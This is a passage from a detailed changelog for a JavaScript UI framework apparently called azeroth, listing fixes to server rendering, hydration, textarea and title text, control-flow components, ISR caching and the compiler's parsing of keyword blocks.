  pending validation in place. Editing the field or submitting still runs the applicable checks.

- Moving an incidental signal read by a resource fetcher could abort a request, rebuild a
  Suspense subtree and discard text typed into it. An autosave effect could send another
  write when a signal read inside the mutation changed. Resource requests now follow
  their explicit triggers, and `mutation.run()` executes its synchronous work untracked.

- Optimistic cart writes now reach the server while their first load is pending or has
  failed. Resources wait for a base before projecting. A projection that cannot use a
  fetched value leaves the last usable value visible, and a confirmed write still reports
  success and reconciles its entry. Refetches and revalidations settle normally.

- **A hole inside a `<textarea>` or a `<title>` served its anchors as text, and text beside one
  blanked the page.** The browser reads a textarea's and a title's content as one text, so the
  `<!--[-->` and `<!--]-->` around a hole were served as visible text, painted before hydration,
  posted by a form without JavaScript (`t=<!--[-->hi<!--]-->`) and shown as `document.title` when
  the shell had no head title, and hydration then rebuilt the whole page, losing focus and anything
  typed. `<textarea>Hello { name }</textarea>` and `<title>Hello { name }</title>` threw
  `TypeError: Cannot read properties of null` on a client render and on client navigation, and a
  hydrating page went blank; `<title>{ name } - Site</title>` showed `<!--[--><!--]--> - Sitehi`.
  Text and holes inside a textarea or a title, in any mix, now join into the element's one text node
  in every mode: the server writes it escaped with no anchors, hydration adopts it in place and
  keeps what the user typed before it ran, and one binding updates it, also after a `document.title`
  write replaced the node. A hole gives the text it gives in any other element: `null`, `undefined`
  and `false` give nothing, an array gives its members in order, a number its digits, and a hole
  whose value is an element or a component's output throws `A hole inside <textarea> gives text`. A
  leading line break in a textarea, written `&#10;`, typed inside a `value="..."` or carried by the
  data, is kept: the server writes one more, as the browser drops the first; one typed between the
  tags follows the markup whitespace rule (beside text, it becomes one space), as before. A CR in a
  textarea's or a title's text, written `&#13;` or carried by the data, is the same character in
  every render (the server and the client template wrote it raw, so the browser read it as a line
  feed while a client render kept it). Children of a textarea are its default text: an update shows
  until the user edits the field, as before. `innerHTML` on a textarea or a title is written inside
  it on the server, as the client writes it, instead of ending the element at a `</textarea>` in the
  value. `<xmp>`, `<iframe>`, `<noembed>` and `<noframes>`, whose content the browser reads as raw
  text, showed anchors or threw the same way; a hole or markup there is now refused (see Changed). A
  page an earlier build served, if a host still pairs it with this bundle, hydrates too: the markers
  inside an HTML textarea or title are one text that hydration repairs (a field the user edited
  before it ran keeps what it showed until a reset), and an svg title's anchors are folded into its
  text.

- **A `<textarea>`'s value was served as an attribute the browser ignores.** `value={ text }`,
  `bind:value={ text }`, `value="hi"` and a `form.register()` spread rendered
  `<textarea value="hi">` on the server, so the field painted empty before hydration and a form
  posted without JavaScript sent an empty value. A static `value="hi"` or a constant
  `value={ 'hi' }` was baked into the client template as the same attribute, so a client render or
  a client navigation showed an empty field. The value is now the textarea's text on the server and
  its value on the client in every render. A static `value="hi"` with no spread before it is the
  textarea's default text, as children are, so text typed before hydration is kept; an expression,
  `bind:value` or a static value after a spread is the value and overwrites it. A CR in the value is
  the same character in every render, as in children, except in a static `value="..."` with no spread
  before it, which reads each CR and CRLF in it, `&#13;` included, as a line feed. A page an earlier
  build served with the attribute is repaired on hydration.

- **`textContent` or `innerHTML` beside a child that is only whitespace compiled clean, failed
  every server render and every `h()` position such as a `<Show>` branch, while the clone rendered
  it.** `<div textContent={ text }> </div>` and the same with `&nbsp;`, `&#9;` or `&#10;` are now
  refused at compile time (see Changed); a child that is only a line break is formatting and is
  still accepted.

- **A `cleanup` block that touched a browser global turned a server-rendered page into a 500.**
  Since 2.1.0-beta.2 a `cleanup { }` block, or `onCleanup()` called in a component or composable
  outside an effect or memo, ran at the end of a server render, so a cleanup such as
  `window.clearTimeout(timer)` threw a bare `ReferenceError` and a `renderToString` page answered
  500 (a streamed page swallowed the error at the end of the stream). During the render it is
  skipped again, as in 2.0, and it runs on the client and after hydration as before.
  `dispose { }`, `onRootDispose()` and a cleanup inside a memo or a `derived` value still run at
  the end of a server render, so they must not need a DOM; move any server-side release there.

- **A reactive value inside a `<Show>`, `<Match>` or `<Switch>` branch froze or threw.** A sole
  `{ expr }` child of `<Show>` or `<Match>`, or a `fallback={ expr }` on `<Show>` or `<Switch>`, was
  read once when the branch was built and never updated. A hole in a branch with two or more
  children, or in a component or fragment placed in a branch, threw NotFoundError the first time
  its value changed to or from an element, including on the `when` flip that mounted it.
  `<Dynamic>` over a fragment-rooted component with its own state threw the same way, outside any
  branch too. Each of these updates when the signals it reads change. `{ () => expr }` and
  `fallback={ () => expr }` are still read once when the branch is built. A sole hole under `let=`
  threw `ReferenceError: <name> is not defined` at mount and in a server render; its `let=` names
  reach it. `<Show when={ user }>{ props.children }</Show>` and a hole whose value holds another
  hole (a list of Shows that hold a hole, `<Card><>{ x }</></Card>`) hydrate in place instead of
  falling back to a client render. The server
  markup of a branch whose sole hole or `fallback` is anything but a bare name in markup position
  or an arrow gains one `<!--[-->` and `<!--]-->` pair, so re-prerender cached pages: a page
  rendered by 2.1.0 still hydrates, through a client render with a development warning.

- **A `{ hole }` alone in a `<Suspense>`, an `<ErrorBoundary>` or a `<RouterProvider>` follows its signals.**
  `<RouterProvider router={ router }>{ signedIn ? <Shell /> : <SignIn /> }</RouterProvider>` stayed at what it
  showed first, and so did a `fallback={ expr }` on a `<Suspense>`; an `<ErrorBoundary>` rebuilt all it held
  when such a hole changed. `<Suspense>{ props.children }</Suspense>` and a fallback that is a function given
  by name are hydrated in place, where the page was rendered again. As in every other place, a choice is built
  again when a value it reads changes, also when it chooses the same: `{ user ? <Shell user={ user } /> : <SignIn /> }`
  starts a new shell for each new `user`, and `<Show when={ user } fallback={ <SignIn /> }><Shell user={ user } /></Show>`
  keeps it. The served markup of these holes gains the pair of comments named above too.

- **A `fallback` given by name gets what it is called with.** `<ErrorBoundary fallback={ failed }>` called
  `failed` without the error and `reset`: it showed `undefined`, and its button to retry did not. The same for
  `props.fallback`, `pick('x')`, a choice between two and a list. A component given by name takes the error
  for its props, so write `fallback={ <Oops /> }` for one that has props.

- **A context reaches the children of a provider that has no element of its own.** A component that calls
  `provideContext(Theme, 'dark')` and renders `<>{ props.children }</>` left its children with the default
  value, as a layout of that shape did with its page; only one with an element around them worked.

- **`<Routes>` mounts what renders several nodes, or text.** A page or a layout whose root is a fragment, and a
  `fallback` or `blocked` UI that is one or answers text, threw a TypeError in the browser, where the server
  rendered it. After a navigation the focus goes to the element such a page marks with `data-route-focus`, or to
  its first one.

- **`catchError` around markup hears its later errors on a hydrated page.** An error thrown later in a hole of that
  markup was unhandled there, where a page the browser rendered gave it to the handler. A handler that throws lets its
  error out of `hydrate()`, as out of `render()`.

- **A hydrated page no longer shows markup as `[object Object]`.** It did so for a hole, a branch or a list that changed
  while the page was being hydrated, as in a header `{ user ? <b>{ user }</b> : <i>guest</i> }` when a component further
  down signs the user in as it is set up, and for markup kept in a constant that is first shown later, as in
  `const menu = <Menu />; <main>{ open ? menu : null }</main>`. A page the browser rendered was right.

- **A cleanup that throws no longer leaves half a served page dead.** Where a `<Suspense>` had to put the content the server
  wrote away again, because the browser did not have its data yet, an error in a cleanup of that content left `hydrate()`
  at once, and what came after it in the page never answered. It is reported as an uncaught error now, as it is when data
  arrives later, and the rest of the page is taken over.

- **A getter that a fallback returns is read once on a served page too.** The `fallback` of a `<Switch>` or a `<Routes>` and
  the content of a `<Match>` followed such a getter (`fallback={ () => named }`) after hydration, but not on a page the
  browser rendered. The guide has it read once. For text that follows, put it in an
  element: `fallback={ () => <p>{ named() }</p> }`.

- **Markup kept in a name answers as its element on a served page.** With `const box = <input />`, `box.focus()` in
  `onMount` or in a click threw "box.focus is not a function" on a page the browser took over. Its methods and properties
  work now, also for markup in a list, an object or a state, and what the setup writes on it, as in `box.title = 'a'`, is
  there once the page is taken over. It is still not the element itself: to compare it with `event.target`, or to hand it
  to a function of the browser or a library, take the element with a `ref`.

- **A hole that holds a literal no longer breaks what follows it.** `<p>x{ 1 }y{ name }</p>` threw "Cannot read properties
  of null" as the browser rendered it, `<p>x { 1 } y { name } z</p>` put the name behind the z, and in
  `<p>x{ 1 }<i>{ name }</i>y</p>` the `<i>` stayed empty. A served page was right.

- **`new` works on a class that a state or a derived holds.** `new Chart(...)`, with `state Chart` for a library that is
  loaded later, threw "Chart is not a constructor", as did `new lib.Chart(...)`.

- **Markup reads the same whatever the lines of its file end in.** In a checkout with CR LF, as Git makes one on Windows, a
  component got the CR in a prop such as `text="..."` written over two lines, and hydration wrote such an attribute and the
  text of a `<style>` again. A line break is now a line feed there, as in an HTML file, and a lone CR in text is a line break
  like any other.

- **A no-break space typed in markup stays one.** Between two elements or holes on a line, as in a price and its currency, it
  became a plain space, where a line can break; only `&nbsp;` was kept. It stays now, and so does every other space that HTML
  takes for text, such as the wide space in front of a line of Japanese or Chinese. Alone in the indentation, where one may
  come with pasted code, it is still dropped: write `&nbsp;` there. `&nbsp;` between the rows or cells of a table broke the page
  in the browser and is dropped too, as no text can stand there. In a component of your own that is named `For`, `&nbsp;` beside
  a row with `let=` is no longer dropped.

- **A carriage return is the same on every page.** The browser reads a raw one as a line feed, so a `<pre>` whose text held
  one was served with a line more than hydration left it, and text and attributes with CR LF data were written again at
  hydration. The server and the compiled templates write it as `&#13;` now, as `escapeText` and `escapeAttr` do for
  markup of your own.

- **A `<pre>` keeps a line feed it starts with.** The browser drops the first one after `<pre>` and `<listing>`, so
  `<pre>&#10;text</pre>` was served without its empty line, which came back at hydration, and a page the browser built never
  had it. With a bound element behind it, as in `<pre>&#10;<b title={ name }>text</b></pre>`, it threw "Cannot read properties
  of null". One more is written now, as for a `<textarea>`.

- **Every named character of HTML works in markup.** The compiler knew 75 names, so `&Eacute;`, `&rArr;`, `&alpha;`,
  `&minus;`, `&lrm;` and some 2,000 others showed as written, and `&star;` was a black star instead of a white one. Every name
  of the HTML standard is read now, in text and in quoted attributes. A number means what it means in HTML: `&#150;` is an en
  dash, `&#0;` and a number past the last character are U+FFFD, and `&#X41;` is read like `&#x41;`. A reference still needs its
  semicolon: `AT&T` and `?a=1&copy=2` stay as they are.

- **Text the server wrote otherwise is put right at hydration.** Text between tags that is no hole was taken over
  without a look at it, so where only the browser knows who is signed in, `<p>Please sign in</p>` stayed in place of
  `<p>Welcome back</p>` for good and without a word. It now gets the text of this page in its own node, as a hole and
  an attribute do.

- **An `<ErrorBoundary>` keeps what the server wrote.** At hydration it threw its content away and built it again, so
  what a visitor had typed before the script ran, in a field that no state drives, was lost, and the focus with it.

  Where its content cannot be taken over, because the served page has other elements or because something throws, the
  browser builds it again, with a warning, and the rest of the page stays. So setup that fails for good runs twice there
  before the fallback shows. A page that differs elsewhere, or in a boundary that holds rows straight in a `<table>`, is
  still built again as a whole. A boundary whose children failed on the server says so in the comment that opens it, and
  builds them in the browser: re-prerender a cached page that shows such a fallback.

  As on the rest of a served page, a name that holds markup stands for its element there and is not that element itself
  (see the entry on kept markup below). Where the setup of a component already calls its methods, the browser builds the
  content of the boundary.

- **A lazy route that fails on a hydrated page leaves the others alone.** A second `<Routes>` that still waited for its
  code kept the served page with dead buttons.

- **Markup kept in a constant still answers when it is shown again.** With `const menu = <Menu />;` and
  `{ open ? menu : null }`, the `onClick`, `onInput` and other delegated handlers in the menu were dead from the
  second opening on, without a word. They now live as long as the component that made the markup, or the element where
  none did. `destroyComponent(element)` still ends them at once.

- **Control flow kept in a constant is shown again.** `const rows = <For ... />;` in `{ open ? rows : null }`, and any
  component whose root is a `<Show>`, a `<For>` or the like, was shown once and never again, and the second place in
  the page that used it stayed empty. It now goes on while it is off the page, comes back up to date and moves to where
  it is used next, like an element. Kept markup with several roots, or a list of kept elements, that moved between two
  places in one element went to the end of that element and stayed there. A kept element was lost for good when it moved
  back to a place between the tags of a component, or out of a `<Portal>`, a `<Transition>` or a `<TransitionGroup>`,
  and after a leave with a `name` it was shown again with the classes of that leave, deaf to the pointer.

- **A hole puts the list it shows in place at once.** The nodes of a list were added at the end of the element and then
  moved, so Chromium requested a frame among them twice. An update of such a list takes about a fifth less time.

- **A page inside a layout can aim the focus when both arrive.** After a navigation into a layout the focus went to the
  layout, although the page in it marks an element with `data-route-focus`. An element that the page focuses itself
  in `onMount` keeps the focus.

- **`<Routes />` and `<Form />` need no attribute.** They threw "Cannot read properties of undefined (reading 'router')"
  on the server and in the browser, where a `<RouterProvider>` around them has the router.

- **`<Dynamic>` hands its children on.** `<Dynamic component={ Card }>text</Dynamic>` dropped what stands between the
  tags, without a word. A component gets it as `children`, as it does under its own name and before any `children` in
  `props`, and an element shows it.

- **A ref box may be made for a wider element.** `createRef()` and `createRef<HTMLElement>()` on a `<button>` were refused by
  the build and `azeroth check`, though the button fits in them. A box for a narrower element still is.

- **Lists may be readonly, and the `each` of a `<For>` may be missing.** `<For each={ rows.data() }>` needed a `?? []` to pass the
  build and `azeroth check`, though a `<For>` renders nothing for a list that is not there yet. A readonly array is
  taken by `<For>`, `<TransitionGroup>`, `<VirtualList>` and the `on` of a `<Suspense>`, so `on={ router.loaders }`
  passes too. Code that reads `ForProps['each']` itself sees the wider type.

- **The children of a `<template>` are its content.** A hole alone in one, its `textContent`, and all children of a
  `<template>` in a `<Show>`, a hole or `h()` were put on the element, so `template.content` was empty. A page with a
  filled `<template>` was rendered again at hydration, which lost what was typed before.

- **A `fallback` is typed by what it may show:** whatever a hole shows, so text, a number, a list and `null`
  too. The build and `azeroth check` refused `<Show fallback={ 'Loading' }>`, and let anything pass on a
  `<Suspense>` or an `<ErrorBoundary>`. On every component that has one they now report an object, a promise
  or `true`, and a function by name that needs more than it is called with, as `(error, reset) => ...` on a `<Show>`.

- **Text beside a hole is hydrated in place inside another hole.** `{ on ? <>Welcome { name }</> : null }` made the
  page render again, with a warning.

- **A read in a branch that the same write closes threw from the write.**
  `<Show when={ user }><i>Hi</i>{ user.name + x }</Show>` with `batch { x = 1; user = null; }`
  read `user.name` on the null before the branch closed, and the batch threw TypeError. The same
  happened in a `<Match>` with more than one child, a `fallback` on `<Show>` or `<Switch>` that
  holds markup, a nested `<Show>`, a ternary hole, a `<Dynamic>` whose component goes null, a
  component, `derived` value, effect or resource inside the branch, and a `<For>` row reading
  `list[i]` that the batch removed; on a single write as well as a batch; when an effect cleared
  `when` during the flush, including one created after the branch; and on a route page the client
  rendered when one batch logs out and navigates to a page that renders at once. A sole `{ expr }`
  child or a `fallback={ expr }`, which froze in 2.1.0 and tracks now (above), runs its read on the
  cleared value on such a write and drops the error the same way. The read can still run on the
  cleared value, once or more, before the branch closes. Its error is now dropped when the effect
  that threw is disposed in the same flush and an effect above it (through any `createRoot` or
  component scope between) either ran after it failed, or is the nearest effect above it that was
  waiting to run and was queued before its run began, and the disposal comes before that round
  ends or before the end of a later round an effect above it is still queued for (an effect
  disposed while queued still counts). That covers any effect that creates effects, not only a
  branch: a keyed `<For>` removing a row, a hole rebuilding its content, a plain effect whose
  re-run replaces its children. The drop does not look at the error, so a genuine bug in such an
  effect is lost with it, including an error a `catchError` or `onUncaughtError` handler rethrew
  and one a cleanup threw when its effect re-ran; the write throws the first error that was not
  dropped. When the nearest effect above it that is waiting to run was not yet waiting when its run
  began, as when it closes its own branch and neither that branch nor an effect between them was
  already waiting, the failure is real and still throws, even when an outer effect also waits; so
  does an effect that disposes itself, or a root that holds it, during its own run and then fails,
  whatever the error. A handler around the read is still called in place, so an `<ErrorBoundary>`
  around a sole `{ expr }` child of `<Show>` or `<Match>`, or around a `fallback={ expr }`, that
  reads the value the batch clears shows its fallback on such a batch and stays on it, where 2.1.0,
  which read these once, switched branches. Code that caught the write no longer sees a dropped
  error: a `try`/`catch` around it, the `catchError` or `<ErrorBoundary>` a resource or stream was
  created under when its settle closes a branch outside it, a stream's `error()` after a chunk,
  `createForm`'s `submitError()`, and a mutation's `run`, which answers `{ ok: true }` where it
  answered `{ ok: false }` and set `error()` though the server had committed. These still throw: a
  read outside the branch; a `<For>` row the write keeps that reads `list[i]` by its old index after
  the write changed another value the row reads and then removed an item before it; a cleanup that
  reads the value when the branch is disposed; a route page that the navigation keeps open while a lazy
  page loads or an async guard runs; a route page hydration adopted from the server markup, when the batch
  logs out before it navigates to a page that renders at once; and the leave of a named `<Transition>` or
  `<TransitionGroup>`. Read the value through `let={ u }` inside the branch, as the control flow section of
  the `azerothjs` README shows.

- **A function child beside `let=` or `index=` compiled clean and threw on first render.** A
  `<Show>`, `<Match>` or `<For>` that declared `let=` or `index=` beside a lone function child
  (`{ () => ... }`) whose body read the declared name threw `ReferenceError: <name> is not defined`
  the first time the branch or row rendered, because the function never receives the name. The
  compiler and azeroth-tsc refuse a lone function child beside a
  declared name as `azeroth/callback-children-removed`, and the message names the declared name and
  says to write the content directly inside the tag and read the name bare. A lone function child
  that never reads the name rendered before and is refused too: unwrap it, or drop the unused
  `let=` or `index=`. A `<For>` with no `let=` or `index=` whose only child is a
  `{ () => ... }` with spaces or tabs beside it on the same line compiled clean and threw when the
  list rendered; the spaces are dropped with an `azeroth/for-row-shape` warning, so it renders like
  the unpadded row. Beside `let=` or `index=` the padded function is refused as
  `azeroth/callback-children-removed`, like the unpadded one. The `azeroth/unsafe-narrow-in-show`
  warning on a `<Show>` with a lone `{ () => ... }` child tells the author to unwrap it before
  declaring the name.

- **An ISR page under `routing: 'prefix'` lost its hreflang links at runtime.** A `render: 'static'`
  page with `revalidate` rendered at runtime, on a miss or a regeneration, carried no
  `<link rel="alternate" hreflang>` links, so a prerendered page lost its set at its first
  regeneration and got it back on the next restart, and kept losing it under a persistent
  `PageCache`. Every runtime render carries the same root-relative set its prerendered file does,
  built from the page's canonical url (one spelling per page: no trailing slash, and the query
  sorted by name), so every spelling of the url that shares one cached copy carries one set and no
  entry holds the host of the request that filled it. A `render: 'server'` page keeps absolute
  hrefs built from the request. Cached entries written without the links are replaced on their
  next regeneration. A prerendered page whose parameter holds `%`, `?` or `#` carries hreflang
  hrefs with those characters escaped, so each link names the page itself.

- **A hole whose value held another live hole or a `<For>` left nodes behind or threw on its next
  change.** `{ ready && <For ...> }`, or a component whose fragment root starts or ends with its own
  `{ expr }`, was cleared from the node list the outer hole saved at its last change, so rows the
  `<For>` added since then survived a hide (`1 > 123 > 23 > 23123`), and a component whose inner
  hole had swapped its first node threw on its next change. The same happened to a `<Portal>` in a
  hole after hydration. A hole clears everything between its own anchors, whatever the inner hole or
  `<For>` did in between, in `render`, in client-only output and after `hydrate`. The same change
  covers a hole that moved from an array starting with text (`["a", <b/>]`) to plain text, which
  kept the array's other nodes, and a fragment component made only of holes, which hydrated as
  `[object Object]` instead of adopting the server markup. After hydration, a route outlet in a
  condition at the end of a `<Show>` branch or of a component inside a hole puts its other value
  where the outlet was, not after the content that follows. A hole that follows a row in a `<table>`
  with no `<tbody>` hydrates and updates when its value is rows, or holds a table section when the
  page loads, such as a `<tfoot>`, a `<For>` of `<tbody>` groups or a row followed by a `<tfoot>`; a
  row value there threw on its first change. A route outlet there, plain or conditional, adopts a
  server-rendered page of rows or of its own sections, and a navigation replaces that page instead
  of leaving it beside the next one. When nothing follows such a hole in the `<tbody>` the browser
  inserted but the ends of the `<Show>` branch, `<Match>`, component or layout around it, or a hole,
  `<For>` or `<Show>` that shows nothing, a table section the hole shows later, as its value or in
  an array, lands in the table after that `<tbody>` instead of inside it, and once a conditional
  outlet there has changed its value, the pages it shows land in the table, so a section page it
  navigates to lands there too. This holds only for the hole the page hydrated: a range the client
  builds again inside that `<tbody>`, such as a `<Show>` hidden and shown again before its hole
  shows a section, puts later sections in the `<tbody>`, as before. The range around the hole and
  the empty ranges after it move into the table with it, so their rows, and rows they show later,
  sit in the table. A hole, `<For>` or `<Show>` after it that already shows rows keeps a later
  section inside the `<tbody>`; write the rows before the hole in an explicit `<tbody>` to keep the
  section out. A value or page that starts with rows and then holds a table section, written in a
  table with no `<tbody>`, has those rows moved out of the `<tbody>` the browser inserted when the
  page hydrates, and rows shown after a section in such a hole sit in the table too, so write an
  explicit `<tbody>` when a rule like `tbody > tr` must match them. In a browser that supports
  `moveBefore`, the moved rows keep their focus and scroll position, and an iframe in them does not
  reload. A hole that returns the element it already shows leaves it in place, so an `<input>` keeps
  its focus, apart from an element the component built while the page was hydrating. Server markup
  is unchanged by that hydration fix.

- **An ISR page whose loader calls the app's own api answered 500 on every production request.** A
  loader that called the typed client with a relative baseUrl threw in ISR's first render and in
  every regeneration, because a shared render carries no request: "there is no origin here", or
  "is not in the manifest this client was built with" from a client built with `{}` (the
  scaffold's server-side shape) or with a stale manifest. A parameterised page with `revalidate`
  and no `staticParams` passed the build and the dev session, then answered 500
  `private, no-store` in production. A shared render reaches the api registered on the App the
  pages are mounted on, in process and anonymously: at `http://localhost`, with no cookie, header
  or Host of the visitor forwarded; GET and HEAD only; with `accept-language` set to the page's
  language. A store entered before the pages were mounted reaches the api handler as it reaches
  the loader (see Changed). `useRequest()` and `args.request` stay null. An api registered only
  on an App that encloses the pages App is not reached, and the loader's error says to register it
  on the App `mountPages` is given. A call that lands on a page instead of an api route (a stale
  manifest, a baseUrl that differs from `register`'s prefix, or a page whose path shadows the
  route) is refused by name, so the render cannot wait on or call itself, unless an edge layer
  before the page rebuilds the Request. A guarded endpoint answers its own 401 or 403, so the page
  is 500 and never cached. An api answer that sets a cookie is refused with the cookie's name,
  because a cookie minted for one anonymous caller must not be served to every visitor;
  `csrfCookie` installed with `app.use` mints no token for that in-process call unless an edge
  layer before it rebuilds the Request, and a browser GET still gets its cookie.

- **The dev session renders an ISR page as a production cache miss does.** Under `azeroth dev` a
  page with `revalidate` rendered per request with the developer's cookie, so a loader that
  depended on identity worked in dev and failed in production. It renders shared and anonymous on
  every request, buffered, `public, max-age=0, must-revalidate`, `x-azeroth-cache: miss`, with
  root-relative hreflang under prefix routing, and keeps nothing. A store entered before
  `devPages` is called reaches the loader, as a store entered before `mountPages` does in
  production, and no store a visitor's request entered does. One reach differs: the session lends
  its own App's api to the pages App it builds, while production reaches only the api registered
  on the App `mountPages` is given.

- **A prerender whose loader rejected said the reason was reported, and reported it nowhere.** The
  build error says what the loader rejected with (an Error's message, or its name, Error when it
  has none, followed by "with no message" when the message is blank or not a string; a string as
  written, or "it rejected with an empty string" when it is blank; other values as JSON, or as
  Node prints them when they have no JSON form; "it rejected without a reason" for undefined or
  null) and carries that value as `cause`. A prerendered page that calls the in-process api names
  the fixes: leave the page's params out of `staticParams` so a request renders it, read its data
  without the client, or use `render: 'server'`.

- **A `<For>` row or a `<Transition>` or `<Portal>` child with spaces beside it compiled clean and
  threw in the browser.** A `<For>` that declared no `let=` or `index=`, a `<Transition>` or a
  `<Portal>`, each the builtin written under its own name, whose child had spaces or tabs beside
  it on the same line, as in `<For each={ list } key={ (r) => r.id }> <li>x</li> </For>` or
  `<Portal> <Modal /> </Portal>`, passed the compiler, the language server, eslint and
  azeroth-tsc. The server rendered the spaces, and the browser threw
  `TypeError: Failed to execute 'insertBefore' on 'Node': parameter 1 is not of type 'Node'`
  (`'appendChild'` for `<Portal>`) on mount, or on a later change to the list after hydration (a
  later toggle, for `<Transition>`). The child is now alone in every mode: the spaces are dropped.
  A `<For>` row, named or not, and a host element that is the child of `<Transition>` or
  `<Portal>` get an `azeroth/for-row-shape` warning for them; beside a row that declares a name
  they were already dropped, without one, and beside any other child of `<Transition>` or
  `<Portal>`, such as the `<Modal />` above, they are dropped without one. A server render of such
  a list, and a hydrated list that never changed, showed a space between rows; inline rows such as
  `<a>` or `<span>` now sit flush with the warning (an islands shell that read `Rated: * * *` reads
  `Rated: ***`), so put the space inside the element or use CSS. Other text beside a row element,
  or beside a host element that is the child of `<Transition>` or `<Portal>`, is refused as
  `azeroth/for-row-shape`, and the message quotes it and says to move it inside the element or
  remove it. Newly refused beside a row that declares `let=` or `index=`, where it rendered with
  the text dropped: a character reference such as `&nbsp;`, `&#160;`, `&#32;` (alone or in a
  run), `&ensp;`, `&emsp;`, `&#9;` or `&#10;`, and a non-breaking or other Unicode space typed
  literally on the element's line. Beside a row that declares neither, and beside a
  `<Transition>` or `<Portal>` child, the same text threw in the browser. GRAMMAR.md now states
  the rule.

- **A keyword block inside an inline event handler, or inside a `class:` or `style:` value, broke
  the component's module.** `<button onClick={ () => { batch { a = 1; b = 2; } } }>` was emitted
  with `batch { ... }` left as written, which is not JavaScript, so `vite build` and the dev server
  failed on it with
  `[PARSE_ERROR] Expected a semicolon or an implicit semicolon after a statement, but found none`,
  while the editor showed no problem. The same held for `untrack`, `effect`, `effect (deps)`,
  `cleanup`, `dispose`, `mount` and a nested `state`, `derived` or `deferred` declaration, on a
  `<For>` row and in an arrow nested in such a handler; a handler on an element under `<Show>`,
  `<Match>`, a fragment or a component already compiled. A handler for the same event as a `bind:`,
  a `class:` or `style:` value, and a `class` or `style` value on an element that also has such a
  directive failed the same way, under those four too. Markup written in a hole compiled in each
  case. The keywords are lowered there as in a function declared in the component body. An
  event handler runs outside the component's scope, so an `effect` there is not disposed with the
  component, and a `cleanup` or `dispose` written directly in the handler never runs (one inside an
  `effect` there runs when that effect re-runs), the same as in a handler declared in the body.
  Markup written inside an event handler, a component's event or `bind:` handler, a `ref`, a
  `class:` or `style:` value, or such a `class` or `style` value was left as written too and failed
  the build with a parse error such as `[PARSE_ERROR] Unterminated regular expression`; it is
  compiled where it stands. A malformed declaration in a markup expression or at module scope, such
  as `state open[] = true;` in a handler, a hole, an attribute or a module-level function, is
  refused with `azeroth/array-suffix` or `azeroth/malformed-declaration`, as the same declaration in
  a function in the component body already was. In a hole, an attribute, a `ref` or at module scope
  `state open[] = true;` was not refused by name before: the type check reported
  `azeroth/syntax: Syntax error: ',' expected.` or the module did not parse, and where the type
  check was off it could compile with its value silently dropped. `derived d = = 1;` compiled into a
  module that did not parse. The exception is the `with` clause of a declaration or an `effect` of
  the component body: a malformed declaration in it, also in a markup expression written in it, is
  not refused by name, and `state open[] = true;` in the `with` clause of a `state`, a `derived`, a
  `deferred` or an `effect` builds with its value dropped, as it did before. Code without these
  keywords compiles as before, apart from a method named like a keyword, such as
  `{ effect(v) { return v; } }`. In an object literal after `=`, `(`, `,`, `return` or another
  expression lead, after a property colon or a conditional colon, or opening a markup expression, a
  value or a `with` option, and in the body of `class Name`, `class Name<T>`, an anonymous `class`
  with no type parameters or a class with a heritage such as `extends Base` or `extends mix(Base)`,
  it is left as written instead of being rewritten into an effect that broke the module, in the
  component body and in markup. Four forms are still rewritten and still break the module: a class
  whose heritage holds a class expression, an anonymous class with type parameters or one that a
  class field holds after `=>` or `new`, an object after a conditional whose first branch has a
  return type, and an object after `>`, `>>`, `>>>` or `void`. GRAMMAR.md lists them. A generic
  arrow written without the trailing comma, such as `<T>(v: T) => v`, is read as an arrow in a
  markup expression, the statements of a handler included. In a hole, an attribute, a `ref`, a
  `class:` or `style:` value or a handler for the same event as a `bind:` it was refused as an
  unclosed `<T>` tag before, in some positions by the dev server alone while `vite build` passed. In
  a statement of the module or of the component body, in a declaration value and inside a keyword
  block it still needs the comma, `<T,>(v: T) => v`, as GRAMMAR.md states, also where the value or
  the block stands in a markup expression. Markup written in a value or a block goes by where that
  value or block stands: where it is itself a statement of the component body the markup's holes,
  attributes and handlers read the arrow without the comma, and where it is nested in a function, a
  handler, a hole or another block, or stands at module scope, they need the comma too. A value
  named like a declaration keyword and followed by `as`, `satisfies`, `instanceof` or `in` is read
  as a value in every writer: `store instanceof Map && load();` as a statement of the component body
  was refused as `azeroth/malformed-declaration`,
  `derived kind = store instanceof Map ? 'map' : 'other';` was refused as
  `azeroth/unterminated-declaration`, and `{ state as T }` in a hole compiled into a module that did
  not parse while the editor showed no problem. GRAMMAR.md now states when such a word names a
  declaration instead, as in `state as = 1;`. A malformed declaration named `as` or `satisfies` used
  to compile, sometimes by dropping code: one with a stray `!` or `,` after the name, as in
  `form as! = { qty: 1 };` or `state as, spare;`, and one whose name ran into the next statement, as
  in `state as` with no `;` and `mark();` on the next line, which dropped `mark();`. Each of the
  three is a syntax error now.

- **A keyword statement on the line after a statement whose `/` the scanner misread was left as
  written.** In a function, an object method, a class method or a class field arrow, `batch { ... }`
  on the line after `const half = width! / 2;` was emitted unchanged and the build failed with the
  same `[PARSE_ERROR]`, because the `/` after the `!` was read as the start of a regular expression.
  The same held after `count++ / 2` and `count-- / 2`, after a member named `in` or `of`, as in
  `stats.in / 2`, after a value named `of`, as in `of / 2`, after a regular expression, and after a
  name whose letters after a non-ASCII letter spell `in` or `of`. The `/` divides there and the
  statement is lowered. The opposite misreading is gone as well: in
  `if (ready) /\d+/.test(text) && mark();`, where a regular expression starts the statement of an
  `if`, a `while` or a `for` written without braces, and in `throw /\d+/;`, the first `/` was read
  as a division and the keyword statement on the next line was left as written; it opens a regular
  expression there. Both hold for a statement and a keyword statement that are each on a line of
  their own in the same body. The entry does not cover a `/` in a markup hole or attribute, in a
  template literal's substitution or at the top level of the component body, nor one whose line goes
  on to close a bracket opened before it, as in `Math.round(width! / 2)`. In a function, a method or
  an arrow written in the component body it does not cover a line that goes on to a second `/` in a
  string or a comment either: `const label = width! / 2 + ' km/h';` and
  `const half = width! / 2; /* it's half */` still fail the build there, because the scan that
  splits the component body reads the first `/` as the start of a regular expression, as before.
  Three readings are known limits, which GRAMMAR.md states. A regular expression that starts a
  statement on the line after `let seen: boolean` with no `;`, or one that follows a no-break space,
  is read as a division. A division right after the `>` that closes a type argument list, as in
  `size as Box<number> / 2` after `as` or `satisfies`, is read as the start of a regular expression
  where a second `/` on its line closes it: a second division, a `/` in a string or a block comment,
  but not a `//` that no `/` or `*` follows. A regular expression divided by a `/` written right
  after its closing `/`, as in `/re// 2`, is read as a division and the rest of its line as a
  comment. Text on that line is then read wrongly, the text of a regular expression as code or code
  as the text of one, so a keyword statement after it, in the same function, method or block and at
  times past its end, can be left as written, and a method named like a keyword can be rewritten.
  After a regular expression read as a division that can happen when its text is not balanced as
